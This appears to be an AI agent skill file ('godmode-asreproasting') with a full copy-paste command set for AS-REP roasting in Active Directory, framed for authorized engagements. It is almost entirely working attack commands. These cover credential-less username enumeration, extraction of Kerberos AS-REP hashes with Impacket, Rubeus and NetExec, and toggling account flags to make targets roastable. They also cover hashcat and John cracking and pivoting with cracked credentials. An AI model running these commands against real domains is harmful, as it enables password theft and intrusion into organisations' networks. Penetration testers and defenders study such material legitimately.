# AS-REP Roasting Command Arsenal — `godmode-asreproasting`

Full copy-paste command set for authorized AD engagements. `SKILL.md` carries the methodology; this file is the long tail. The distinguishing strength of AS-REP roasting is **no valid domain credentials required** — a username (or an enumerable list) is enough. Replace `domain.local`, `DC_IP`, `user`, `pass` as needed.

Legend: `$krb5asrep$23$` = RC4 (hashcat **18200**), fast; `$krb5asrep$17$` = AES128 (hashcat **32100**); `$krb5asrep$18$` = AES256 (hashcat **32200**); AES is slow.

---

## 1. Build a username list (no creds)

```bash
# RID cycling via null/guest session
nxc smb DC_IP -u guest -p '' --rid-brute 10000 | grep SidTypeUser | awk -F'\\\\' '{print $2}' | awk '{print $1}' > users.txt
nxc smb DC_IP -u '' -p '' --rid-brute 10000                       # true null session
impacket-lookupsid domain.local/guest@DC_IP -no-pass              # SID brute alt
# Kerberos user enumeration (quiet, Kerberos-only) — validates which names exist
kerbrute userenum -d domain.local --dc DC_IP users_candidate.txt -o valid_users.txt
# From an authenticated LDAP pull (if you later get a cred)
nxc ldap DC_IP -u user -p pass --users | awk '{print $1}' > users.txt
# OSINT name patterns: first.last / flast / first_last from LinkedIn/email format
# (generate with username-anarchy or a custom permutation list)
```

Error-code key for enumeration:
- `KDC_ERR_PREAUTH_REQUIRED` → **valid** user (pre-auth on).
- `KDC_ERR_C_PRINCIPAL_UNKNOWN` → user does not exist.
- A straight **AS-REP returned** → **valid AND no-preauth** = immediately roastable.

---

## 2. Find no-preauth accounts (authenticated)

```powershell
# PowerView
Get-DomainUser -PreauthNotRequired | select samaccountname,useraccountcontrol,lastlogontimestamp
```

```bash
# ldapsearch: UAC bit DONT_REQ_PREAUTH = 0x400000 = 4194304
ldapsearch -x -H ldap://DC_IP -D 'user@domain.local' -w pass -b 'DC=domain,DC=local' \
  '(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' sAMAccountName userAccountControl
# NetExec enumerate + roast
nxc ldap DC_IP -u user -p pass --asreproast asrep.txt
```

### BloodHound Cypher triage

```cypher
// No-preauth users (DontReqPreAuth) with a path to high value — roast these first
MATCH (u:User {dontreqpreauth:true, enabled:true}) RETURN u.name, u.lastlogon
MATCH (u:User {dontreqpreauth:true}),(g:Group) WHERE g.name STARTS WITH 'DOMAIN ADMINS'
MATCH p=shortestPath((u)-[*1..]->(g)) RETURN u.name, length(p) ORDER BY length(p)
```

---

## 3. Request & extract AS-REPs

```bash
# Impacket GetNPUsers — credential-less, whole list
GetNPUsers.py domain.local/ -dc-ip DC_IP -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
# Single known user, no creds
GetNPUsers.py domain.local/svc-legacy -dc-ip DC_IP -no-pass -format hashcat
# Authenticated (enumerates no-preauth accounts for you, then roasts)
GetNPUsers.py domain.local/user:pass -dc-ip DC_IP -request -format hashcat -outputfile asrep.txt
# John format instead of hashcat
GetNPUsers.py domain.local/ -dc-ip DC_IP -usersfile users.txt -no-pass -format john -outputfile asrep_john.txt
```

```powershell
# Rubeus (Windows, domain context)
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt          # all no-preauth accounts
Rubeus.exe asreproast /user:svc-legacy /format:hashcat /nowrap    # one account
Rubeus.exe asreproast /format:hashcat /nowrap /ou:'OU=Legacy,DC=domain,DC=local'   # scope by OU
```

```bash
# NetExec (bulk, authenticated)
nxc ldap DC_IP -u user -p pass --asreproast asrep.txt
nxc ldap DC_IP -u user -H <NTLM> --asreproast asrep.txt           # pass-the-hash
```

---

## 4. Targeted AS-REP roast (flip DONT_REQ_PREAUTH after an ACL win)

```powershell
# PowerView: set the flag, roast, RESTORE (XOR toggles the bit both times)
Set-DomainObject -Identity victim -XOR @{useraccountcontrol=4194304}
Rubeus.exe asreproast /user:victim /format:hashcat /nowrap
Set-DomainObject -Identity victim -XOR @{useraccountcontrol=4194304}    # restore
```

```bash
# bloodyAD: add flag -> roast -> remove flag
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add uac victim -f DONT_REQ_PREAUTH
GetNPUsers.py domain.local/victim -dc-ip DC_IP -no-pass -format hashcat -outputfile victim.txt
bloodyAD -u attacker -p pass -d domain.local --host DC_IP remove uac victim -f DONT_REQ_PREAUTH

# Impacket: targeted flip + roast in one wrapper (where available in your toolset)
# otherwise modify UAC via ldap/rpc then GetNPUsers as above
```

Always **restore the original UAC** — a lingering DONT_REQ_PREAUTH is a weakness you introduced and a detectable artifact (Event 4738).

---

## 5. Cracking (hashcat / John)

```bash
# RC4 AS-REP (etype 23) — fast
hashcat -m 18200 asrep.txt rockyou.txt -r rules/best64.rule -O -w 3
hashcat -m 18200 asrep.txt -a 3 '?u?l?l?l?l?d?d?d?d' -O            # masked brute
hashcat -m 18200 asrep.txt rockyou.txt -r rules/OneRuleToRuleThemAll.rule
# John
john --format=krb5asrep --wordlist=rockyou.txt asrep.txt
john --show --format=krb5asrep asrep.txt
# AES AS-REP appears when the account/domain enforces AES — slow; lean on themed/weak candidates.
hashcat -m 32100 asrep_aes128.txt rockyou.txt -r rules/best64.rule -w 3   # etype 17 (AES128)
hashcat -m 32200 asrep_aes256.txt rockyou.txt -r rules/best64.rule -w 3   # etype 18 (AES256)
```

No-preauth accounts are frequently **legacy service accounts, appliances, old integrations** — themed wordlists (`<App>2019!`, vendor defaults, product names) hit often.

---

## 6. Validate + pivot

```bash
nxc smb DC_IP -u svc-legacy -p 'CrackedP@ss!'                      # confirm cred
nxc ldap DC_IP -u svc-legacy -p 'CrackedP@ss!' --users            # now authenticated -> full recon
# Re-run godmode-ad-recon / BloodHound from the new identity
```

---

## 7. Clock / ccache hygiene

```bash
sudo ntpdate DC_IP            # skew >5 min breaks AS requests
klist ; export KRB5CCNAME=/tmp/user.ccache
```
